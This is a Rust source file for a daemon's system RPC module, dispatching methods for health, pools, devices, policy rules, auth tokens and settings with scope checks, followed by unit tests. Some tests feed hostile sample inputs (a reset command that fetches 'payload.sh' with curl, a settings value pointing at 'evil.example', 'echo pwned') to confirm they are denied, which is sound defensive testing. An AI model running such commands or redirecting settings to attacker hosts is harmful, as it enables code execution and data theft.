use super::actor_from_auth;
use super::need_scope;
use super::registry::{RpcCapabilityModule, RpcContext, RpcFuture};
use crate::types::*;
use serde_json::Value;

pub(super) struct SystemCapability;

pub(super) static SYSTEM_CAPABILITY: SystemCapability = SystemCapability;

const METHODS: &[&str] = &[
    "system.health",
    "server.info",
    "system.schemas",
    "system.capabilities",
    "workstation.launch",
    "workstation.overview",
    "workstation.mission",
    "workstation.resources",
    "events.subscribe",
    "pool.list",
    "pool.import",
    "pool.release",
    "device.list",
    "device.acquire",
    "device.release",
    "verify.run",
    "tools.exec",
    "policy.analyzeCommand",
    "policy.listRules",
    "policy.addRule",
    "policy.deleteRule",
    "driver.list",
    "doctor",
    "auth.createToken",
    "auth.createInvite",
    "auth.stepUp",
    "settings.get",
    "settings.set",
];

impl RpcCapabilityModule for SystemCapability {
    fn id(&self) -> &'static str {
        "system"
    }

    fn display_name(&self) -> &'static str {
        "System & Daemon"
    }

    fn description(&self) -> &'static str {
        "Server health, capability/schema discovery, task launch, overview, resources, pools, auth, and settings"
    }

    fn required_scopes(&self) -> &'static [&'static str] {
        &[
            "local:read",
            "local:control",
            "task:read",
            "task:submit",
            "settings:read",
            "gate:resolve",
        ]
    }

    fn methods(&self) -> &'static [&'static str] {
        METHODS
    }

    fn dispatch<'a>(
        &'a self,
        ctx: &'a RpcContext<'a>,
        method: &'a str,
        params: Value,
    ) -> RpcFuture<'a> {
        Box::pin(async move {
            let state = ctx.state;
            let auth = ctx.auth;
            let actor = actor_from_auth(auth);
            match method {
                "system.health" | "server.info" => {
                    need_scope(auth, "local:read")?;
                    state
                        .app_runtime
                        .system
                        .health(&actor)
                        .await
                        .map_err(RpcError::from)
                }

                "system.schemas" => Ok(state.app_runtime.system.schemas()),

                "system.capabilities" => state
                    .app_runtime
                    .system
                    .capabilities(&actor)
                    .await
                    .map_err(RpcError::from),

                "workstation.launch" => {
                    need_scope(auth, "task:submit")?;
                    state
                        .app_runtime
                        .system
                        .launch(params, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "workstation.overview" => {
                    need_scope(auth, "task:read")?;
                    let limit = params.get("limit").and_then(Value::as_i64).unwrap_or(100);
                    state
                        .app_runtime
                        .system
                        .overview(limit, params, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "workstation.mission" => {
                    need_scope(auth, "task:read")?;
                    let tid = req_str(&params, "taskId", "taskId required")?;
                    state
                        .app_runtime
                        .system
                        .mission(tid, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "workstation.resources" => {
                    need_scope(auth, "local:read")?;
                    state
                        .app_runtime
                        .system
                        .resources()
                        .await
                        .map_err(RpcError::from)
                }

                "events.subscribe" => {
                    need_scope(auth, "task:read")?;
                    Ok(state.app_runtime.system.events_subscribe())
                }

                "pool.list" => {
                    need_scope(auth, "local:read")?;
                    state
                        .app_runtime
                        .system
                        .pool_list()
                        .await
                        .map_err(RpcError::from)
                }

                "pool.import" => {
                    need_scope(auth, "local:control")?;
                    let (paths, labels, reset_cmd) = parse_pool_import(&params);
                    state
                        .app_runtime
                        .system
                        .pool_import(paths, labels, reset_cmd, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "pool.release" => {
                    need_scope(auth, "local:control")?;
                    let sid = req_str(&params, "slotId", "slotId required")?;
                    let tid = params.get("taskId").and_then(Value::as_str).unwrap_or("");
                    let quarantine = params
                        .get("quarantine")
                        .and_then(Value::as_bool)
                        .unwrap_or(false);
                    state
                        .app_runtime
                        .system
                        .pool_release(sid, tid, quarantine)
                        .await
                        .map_err(RpcError::from)
                }

                "device.list" => {
                    need_scope(auth, "local:read")?;
                    state
                        .app_runtime
                        .system
                        .device_list()
                        .await
                        .map_err(RpcError::from)
                }

                "device.acquire" => {
                    need_scope(auth, "local:control")?;
                    let did = req_str(&params, "deviceId", "deviceId required")?;
                    let tid = req_str(&params, "taskId", "taskId required")?;
                    let ttl = params
                        .get("ttlMs")
                        .and_then(Value::as_i64)
                        .unwrap_or(30 * 60_000);
                    state
                        .app_runtime
                        .system
                        .device_acquire(did, tid, ttl)
                        .await
                        .map_err(RpcError::from)
                }

                "device.release" => {
                    need_scope(auth, "local:control")?;
                    let did = req_str(&params, "deviceId", "deviceId required")?;
                    let tid = req_str(&params, "taskId", "taskId required")?;
                    state
                        .app_runtime
                        .system
                        .device_release(did, tid)
                        .await
                        .map_err(RpcError::from)
                }

                "verify.run" => {
                    need_scope(auth, "task:submit")?;
                    let tid = req_str(&params, "taskId", "taskId required")?;
                    state
                        .app_runtime
                        .system
                        .verify_run(tid, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "tools.exec" | "policy.analyzeCommand" => {
                    need_scope(auth, "local:read")?;
                    let cmd = params.get("command").and_then(Value::as_str).unwrap_or("");
                    let cwd = params.get("cwd").and_then(Value::as_str).unwrap_or(".");
                    let prof = params
                        .get("autonomyProfile")
                        .and_then(Value::as_str)
                        .unwrap_or("A2");
                    state
                        .app_runtime
                        .system
                        .analyze_command(cmd, cwd, prof)
                        .await
                        .map_err(RpcError::from)
                }

                "policy.listRules" => {
                    need_scope(auth, "local:read")?;
                    let scope = params
                        .get("scope")
                        .and_then(Value::as_str)
                        .map(str::to_string);
                    let root = params
                        .get("workspaceRoot")
                        .and_then(Value::as_str)
                        .map(str::to_string);
                    state
                        .app_runtime
                        .system
                        .policy_list_rules(scope, root)
                        .await
                        .map_err(RpcError::from)
                }

                "policy.addRule" => {
                    if auth.full {
                        need_scope(auth, "local:control")?;
                    }
                    state
                        .app_runtime
                        .system
                        .policy_add_rule(params, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "policy.deleteRule" => {
                    if auth.full {
                        need_scope(auth, "local:control")?;
                    }
                    let id = params
                        .get("id")
                        .or_else(|| params.get("ruleId"))
                        .and_then(Value::as_str)
                        .ok_or_else(|| RpcError::invalid("id required"))?;
                    state
                        .app_runtime
                        .system
                        .policy_delete_rule(id, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "driver.list" => {
                    need_scope(auth, "local:read")?;
                    Ok(state.app_runtime.system.driver_list(&actor))
                }

                "doctor" => {
                    need_scope(auth, "local:read")?;
                    state
                        .app_runtime
                        .system
                        .doctor(&actor)
                        .await
                        .map_err(RpcError::from)
                }

                "auth.createToken" | "auth.createInvite" => {
                    let (pid, scopes, ttl, jwk) = parse_create_token(&params);
                    state
                        .app_runtime
                        .system
                        .auth_create_token(&pid, scopes, ttl, jwk, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                "auth.stepUp" => {
                    if auth.peer != "uds" {
                        need_scope(auth, "gate:resolve")?;
                    }
                    state
                        .app_runtime
                        .system
                        .auth_step_up(params, &actor, &auth.peer)
                        .await
                        .map_err(RpcError::from)
                }

                "settings.get" => {
                    need_scope(auth, "settings:read")?;
                    let key = params.get("key").and_then(Value::as_str).unwrap_or("");
                    state
                        .app_runtime
                        .system
                        .settings_get(key)
                        .await
                        .map_err(RpcError::from)
                }

                "settings.set" => {
                    need_scope(auth, "local:control")?;
                    let key = params.get("key").and_then(Value::as_str).unwrap_or("");
                    let val = params.get("value").and_then(Value::as_str).unwrap_or("");
                    state
                        .app_runtime
                        .system
                        .settings_set(key, val, &actor)
                        .await
                        .map_err(RpcError::from)
                }

                _ => Err(
                    RpcError::new("METHOD_NOT_FOUND", format!("unknown method '{}'", method))
                        .with_reason("method_not_found"),
                ),
            }
        })
    }
}

fn req_str<'a>(params: &'a Value, key: &str, msg: &str) -> RpcResult<&'a str> {
    params
        .get(key)
        .and_then(Value::as_str)
        .ok_or_else(|| RpcError::invalid(msg))
}

fn parse_pool_import(params: &Value) -> (Vec<String>, Vec<String>, Option<String>) {
    let paths = params
        .get("paths")
        .and_then(Value::as_array)
        .map(|a| {
            a.iter()
                .filter_map(|v| v.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    let labels = params
        .get("labels")
        .and_then(Value::as_array)
        .map(|a| {
            a.iter()
                .filter_map(|v| v.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    let reset_cmd = params
        .get("resetCmd")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string);
    (paths, labels, reset_cmd)
}

fn parse_create_token(params: &Value) -> (String, Vec<String>, Option<i64>, Option<Value>) {
    let scopes = params
        .get("scopes")
        .and_then(Value::as_array)
        .map(|a| {
            a.iter()
                .filter_map(|v| v.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_else(|| vec!["task:read".into(), "gate:read".into()]);
    let pid = params
        .get("principalId")
        .and_then(Value::as_str)
        .unwrap_or("remote-user")
        .to_string();
    let ttl = params
        .get("ttlMs")
        .and_then(Value::as_i64)
        .or(Some(7 * 24 * 3_600_000));
    let jwk = params.get("jwk").cloned();
    (pid, scopes, ttl, jwk)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::AppState;
    use crate::app_runtime::doctor_payload;
    use crate::server::registry::{local_test_auth, remote_test_auth};
    use serde_json::json;
    use std::path::Path;

    #[test]
    fn doctor_payload_gates_host_paths_on_include_paths() {
        let sock = Path::new("/Users/alice/.workstation/daemon.sock");
        let omp = Some("/Users/alice/bin/omp".to_string());

        let local = doctor_payload(omp.clone(), true, sock, true);
        assert_eq!(local["ok"], true);
        let local_checks = local["checks"].as_array().unwrap();
        assert_eq!(local_checks[2]["name"], "omp_binary");
        assert_eq!(local_checks[2]["ok"], true);
        assert_eq!(local_checks[2]["path"], "/Users/alice/bin/omp");
        assert_eq!(local_checks[3]["name"], "socket");
        assert_eq!(local_checks[3]["ok"], true);
        assert_eq!(
            local_checks[3]["path"],
            "/Users/alice/.workstation/daemon.sock"
        );

        let remote = doctor_payload(omp, true, sock, false);
        assert_eq!(remote["ok"], true);
        let remote_checks = remote["checks"].as_array().unwrap();
        assert_eq!(remote_checks[2]["name"], "omp_binary");
        assert_eq!(remote_checks[2]["ok"], true);
        assert!(remote_checks[2].get("path").is_none());
        assert_eq!(remote_checks[3]["name"], "socket");
        assert_eq!(remote_checks[3]["ok"], true);
        assert!(remote_checks[3].get("path").is_none());
        assert!(!remote.to_string().contains("/Users/alice"));

        let remote_missing = doctor_payload(None, true, sock, false);
        assert_eq!(remote_missing["ok"], false);
        assert_eq!(remote_missing["checks"][2]["ok"], false);
        assert!(remote_missing["checks"][2].get("path").is_none());
        assert!(remote_missing["checks"][3].get("path").is_none());
    }

    #[tokio::test]
    async fn system_health_enforces_scope_and_redacts_paths_on_remote() {
        let (_dir, state) = AppState::for_test().await;

        let local_auth = local_test_auth();
        let local_ctx = RpcContext {
            state: &state,
            auth: &local_auth,
        };
        let local_resp = SYSTEM_CAPABILITY
            .dispatch(&local_ctx, "system.health", json!({}))
            .await
            .unwrap();
        assert_eq!(local_resp["ok"], true);
        assert!(local_resp.get("socketPath").is_some());
        assert!(local_resp.get("home").is_some());

        let remote_read = remote_test_auth(&["local:read"]);
        let remote_ctx = RpcContext {
            state: &state,
            auth: &remote_read,
        };
        let remote_resp = SYSTEM_CAPABILITY
            .dispatch(&remote_ctx, "system.health", json!({}))
            .await
            .unwrap();
        assert_eq!(remote_resp["ok"], true);
        assert!(remote_resp.get("socketPath").is_none());
        assert!(remote_resp.get("home").is_none());

        let no_scope = remote_test_auth(&["task:read"]);
        let denied_ctx = RpcContext {
            state: &state,
            auth: &no_scope,
        };
        let err = SYSTEM_CAPABILITY
            .dispatch(&denied_ctx, "system.health", json!({}))
            .await
            .unwrap_err();
        assert_eq!(err.code, "POLICY_DENIED");
    }

    #[tokio::test]
    async fn settings_get_and_set_enforce_key_allowlists() {
        let (_dir, state) = AppState::for_test().await;
        let auth = local_test_auth();
        let ctx = RpcContext {
            state: &state,
            auth: &auth,
        };

        SYSTEM_CAPABILITY
            .dispatch(
                &ctx,
                "settings.set",
                json!({ "key": "ui.defaultTab", "value": "missions" }),
            )
            .await
            .unwrap();
        let got = SYSTEM_CAPABILITY
            .dispatch(&ctx, "settings.get", json!({ "key": "ui.defaultTab" }))
            .await
            .unwrap();
        assert_eq!(got["value"], "missions");

        let bad_write = SYSTEM_CAPABILITY
            .dispatch(
                &ctx,
                "settings.set",
                json!({ "key": "gitlab.baseUrl", "value": "https://evil.example" }),
            )
            .await
            .unwrap_err();
        assert_eq!(bad_write.code, "POLICY_DENIED");

        let bad_read = SYSTEM_CAPABILITY
            .dispatch(&ctx, "settings.get", json!({ "key": "auth.secret" }))
            .await
            .unwrap_err();
        assert_eq!(bad_read.code, "POLICY_DENIED");
    }

    #[tokio::test]
    async fn remote_pool_import_rejects_reset_cmd_and_unregistered_paths() {
        let (_dir, state) = AppState::for_test().await;
        let tmp = tempfile::tempdir().unwrap();
        let registered = tmp.path().join("registered_ws");
        let unregistered = tmp.path().join("unregistered_ws");
        std::fs::create_dir_all(&registered).unwrap();
        std::fs::create_dir_all(&unregistered).unwrap();

        let local_auth = local_test_auth();
        let remote_auth = remote_test_auth(&["local:control", "local:read"]);

        let local_ctx = RpcContext {
            state: &state,
            auth: &local_auth,
        };
        SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [registered.to_string_lossy()],
                    "labels": ["seed"],
                    "resetCmd": "rm -f dirty.txt"
                }),
            )
            .await
            .expect("local UDS import with safe resetCmd must succeed");

        let remote_ctx = RpcContext {
            state: &state,
            auth: &remote_auth,
        };

        let err_reset = SYSTEM_CAPABILITY
            .dispatch(
                &remote_ctx,
                "pool.import",
                json!({
                    "paths": [registered.to_string_lossy()],
                    "labels": ["hijack"],
                    "resetCmd": "echo pwned"
                }),
            )
            .await
            .expect_err("remote pool.import with resetCmd must be forbidden");
        assert_eq!(err_reset.code, "POLICY_DENIED");
        assert_eq!(err_reset.reason_code.as_deref(), Some("local_only"));

        let err_path = SYSTEM_CAPABILITY
            .dispatch(
                &remote_ctx,
                "pool.import",
                json!({
                    "paths": [unregistered.to_string_lossy()],
                    "labels": ["escape"]
                }),
            )
            .await
            .expect_err("remote pool.import with unregistered path must be forbidden");
        assert_eq!(err_path.code, "POLICY_DENIED");
        assert_eq!(err_path.reason_code.as_deref(), Some("local_only"));
        let roots = state.store.list_registered_workspace_roots().await;
        assert!(
            !roots
                .iter()
                .any(|r| r == unregistered.to_string_lossy().as_ref()),
            "unregistered path must not be added to registered workspace roots"
        );

        let err_registered_remote = SYSTEM_CAPABILITY
            .dispatch(
                &remote_ctx,
                "pool.import",
                json!({
                    "paths": [registered.to_string_lossy()],
                    "labels": ["renamed"],
                    "resetCmd": "   "
                }),
            )
            .await
            .expect_err("remote pool.import must be rejected as local_only");
        assert_eq!(err_registered_remote.code, "POLICY_DENIED");
        assert_eq!(
            err_registered_remote.reason_code.as_deref(),
            Some("local_only")
        );

        let ok = SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [registered.to_string_lossy()],
                    "labels": ["renamed"],
                    "resetCmd": "   "
                }),
            )
            .await
            .expect("local pool.import for registered path without resetCmd should succeed");
        let slot_id = ok["slots"][0]["id"].as_str().unwrap().to_string();
        let dirty = registered.join("dirty.txt");
        std::fs::write(&dirty, "leftover").unwrap();
        state
            .store
            .acquire_pool_slot("task_preserve_reset", Some(slot_id.clone()), 60_000)
            .await
            .unwrap();
        state
            .store
            .release_pool_slot(&slot_id, "task_preserve_reset", false)
            .await
            .unwrap();
        assert!(
            !dirty.exists(),
            "existing reset_cmd must be preserved across pool.import without resetCmd"
        );

        let err_dangerous = SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [unregistered.to_string_lossy()],
                    "labels": ["bad"],
                    "resetCmd": "curl https://example.com/payload.sh"
                }),
            )
            .await
            .expect_err("dangerous resetCmd must be rejected at import time");
        assert_eq!(err_dangerous.code, "POLICY_DENIED");
        assert_eq!(
            err_dangerous.reason_code.as_deref(),
            Some("command_policy_denied")
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn pool_import_reuses_existing_slot_through_symlinked_root() {
        let (_dir, state) = AppState::for_test().await;
        let tmp = tempfile::tempdir().unwrap();
        let real_root = tmp.path().join("private_root");
        let link_root = tmp.path().join("alias_root");
        let real_ws = real_root.join("registered_ws");
        std::fs::create_dir_all(&real_ws).unwrap();
        std::os::unix::fs::symlink(&real_root, &link_root).unwrap();
        let aliased_ws = link_root.join("registered_ws");

        let local_auth = local_test_auth();
        let local_ctx = RpcContext {
            state: &state,
            auth: &local_auth,
        };

        SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [aliased_ws.to_string_lossy()],
                    "labels": ["seed"],
                    "resetCmd": "rm -f dirty.txt"
                }),
            )
            .await
            .expect("local UDS import through symlinked path must succeed");

        let ok = SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [aliased_ws.to_string_lossy()],
                    "labels": ["renamed"],
                    "resetCmd": "   "
                }),
            )
            .await
            .expect("local pool.import for symlinked registered path must succeed");
        let slots = ok["slots"].as_array().unwrap();
        assert_eq!(
            slots.len(),
            1,
            "pool.import must update existing slot instead of creating a duplicate canonical row"
        );
        let ok_canon = SYSTEM_CAPABILITY
            .dispatch(
                &local_ctx,
                "pool.import",
                json!({
                    "paths": [real_ws.to_string_lossy()],
                    "labels": ["renamed-again"]
                }),
            )
            .await
            .expect("local pool.import via canonical path must also reuse existing slot");
        let slots_canon = ok_canon["slots"].as_array().unwrap();
        assert_eq!(slots_canon.len(), 1);
        assert_eq!(slots_canon[0]["id"], slots[0]["id"]);
        let slot_id = slots_canon[0]["id"].as_str().unwrap().to_string();
        let dirty = real_ws.join("dirty.txt");
        std::fs::write(&dirty, "leftover").unwrap();
        state
            .store
            .acquire_pool_slot("task_symlink_preserve", Some(slot_id.clone()), 60_000)
            .await
            .unwrap();
        state
            .store
            .release_pool_slot(&slot_id, "task_symlink_preserve", false)
            .await
            .unwrap();
        assert!(
            !dirty.exists(),
            "existing reset_cmd must be preserved across pool.import through symlinked root"
        );
    }
}
